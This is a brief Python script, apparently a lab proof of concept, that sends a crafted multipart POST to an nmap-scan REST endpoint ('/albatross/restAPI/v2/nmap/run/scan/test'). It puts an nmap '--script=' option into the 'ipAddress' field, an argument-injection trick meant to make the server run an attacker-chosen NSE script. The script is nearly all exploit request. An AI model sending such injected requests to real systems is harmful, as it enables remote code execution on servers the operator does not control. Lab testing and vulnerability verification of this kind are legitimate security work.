import socket

target_ip = "your lab ip-address"
target_port = 8080

boundary = "----LabBoundary7MA4YWxkTrZu0gW"
body = (
    f"--{boundary}\r\n"
    'Content-Disposition: form-data; name="ipAddress"\r\n\r\n'
    "--script=/root/agile3/patches/test_placeholder.nse\r\n"
    f"--{boundary}--\r\n"
)

request = (
    "POST /albatross/restAPI/v2/nmap/run/scan/test HTTP/1.1\r\n"
    f"Host: {target_ip}:{target_port}\r\n"
    f"Content-Type: multipart/form-data; boundary={boundary}\r\n"
    f"Content-Length: {len(body.encode('utf-8'))}\r\n"
    "Connection: close\r\n\r\n"
    f"{body}"
)

with socket.create_connection((target_ip, target_port), timeout=5) as sock:
    sock.sendall(request.encode("utf-8"))
    sock.recv(1024)

print("Sent lab verification HTTP POST request")
